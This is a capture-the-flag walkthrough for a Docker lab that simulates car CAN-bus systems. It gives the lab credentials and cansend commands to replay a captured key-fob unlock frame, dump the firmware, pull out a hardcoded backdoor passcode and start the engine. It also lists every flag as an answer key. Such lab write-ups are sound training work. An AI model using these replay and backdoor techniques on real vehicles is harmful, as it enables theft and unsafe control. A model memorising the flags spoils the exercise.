# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this
capstone box, written after actually building both Docker images,
wiring them together on a real Docker network, and chaining all three
Ridgeline techniques end to end for real: rolling-code replay, the
gateway's origin-blind relay, and the firmware-dump backdoor. No flag
below was read off disk as a shortcut.

## Before you start

Build and run both hosts per the [README](README.md#running-it):

```bash
docker network create rl-god-net
docker build -t ctf-boxes/ridgeline-god-enginestart-gateway:latest -f docker/gateway/Dockerfile .
docker build -t ctf-boxes/ridgeline-god-enginestart-headunit:latest -f docker/headunit/Dockerfile .
docker run -d --network rl-god-net --network-alias gateway --cap-add=NET_ADMIN \
    -e CTF_SECRET=<any-string> ctf-boxes/ridgeline-god-enginestart-gateway:latest
docker run -d --network rl-god-net --cap-add=NET_ADMIN -e CTF_SECRET=<any-string> \
    -e GATEWAY_HOST=gateway -p 2222:22 ctf-boxes/ridgeline-god-enginestart-headunit:latest
```

SSH into `headunit` only -- `tech` / `Tallow-Diag#1`.

## Flags 1-3 -- recon

```
vcan0  110 -> HLC{3441320b21}
vcan0  120 -> HLC{7507ed6a30}
vcan0  130 -> HLC{042b32ebb3}
```

## Flags 4 and 5 -- capture and replay the fob

`headunit`'s keyless-entry fob transmits a validly-signed
`remote_unlock` frame on `0x502` every few seconds. One catch worth
noting from testing this live: the fob's own *automatic* periodic
send never actually reaches the gateway on its own, since the relay's
forwarding thread listens on the exact same local bus object the fob
sends from, and SocketCAN doesn't loop a socket's own frames back to
itself. That's not a dead end -- it's exactly why the README says to
sniff once and `cansend` it back yourself, as a separate process:

```bash
candump vcan0   # capture one 0x502 frame, e.g.:
# vcan0  502   [7]  01 00 04 19 65 98 D9
cansend vcan0 502#01.00.04.19.65.98.D9   # replay #1 -> flag 4 (fresh unlock)
cansend vcan0 502#01.00.04.19.65.98.D9   # replay #2 -> flag 5 (same frame, still valid)
```

```
vcan0  540/541 -> HLC{97ec35a211}   (flag 4, first acceptance -- unlocked)
vcan0  542/543 -> HLC{b481f356a2}   (flag 5, replay still valid -- no freshness check)
```

## Flags 6-8 -- dump the firmware

Once unlocked, request a firmware dump on `0x503` (falls inside
`headunit`'s `0x500-0x5FF` relay window, same gap as
[`ridgeline-legendary-gatewaybypass`](../ridgeline-legendary-gatewaybypass)).
The gateway mirrors the firmware back as a run of plain 8-byte chunks
starting at `0x550`, one chunk per frame, which need to be reassembled
in arrival order and concatenated:

```bash
cansend vcan0 503#0000000000000000
```

Reassembled 192 bytes, then `strings` over them:

```
TALLOW_ENGINE_ECU_V1.0
HLC{5877e77bb2}
HLC{c8200c0626}
HLC{3631585817}
BACKDOOR=OVR-7734
```

Flags 6, 7, and 8: `HLC{5877e77bb2}`, `HLC{c8200c0626}`,
`HLC{3631585817}` -- and right next to them, the hardcoded recovery
passcode: `OVR-7734`.

## Flag 9 -- submit the backdoor passcode

`0x504` takes the passcode as raw ASCII bytes (it's exactly 8
characters, so it fits one classic-CAN frame with no ISO-TP needed):

```bash
cansend vcan0 504#4F.56.52.2D.37.37.33.34    # "OVR-7734"
```

```
vcan0  544/545 -> HLC{4840898eff}
```

## Flag 10 -- confirm the engine is running

```bash
cansend vcan0 505#0000000000000000
```

```
vcan0  546/547 -> HLC{118e3d7e5b}
```

Three teams, three individually-reasonable decisions, one complete
chain: a captured fob transmission that should have expired the
instant it was used, crossing a bus boundary it should never have
reached, to unlock a diagnostic backdoor whose only protection was a
passcode sitting in plain text inside the thing it protects.
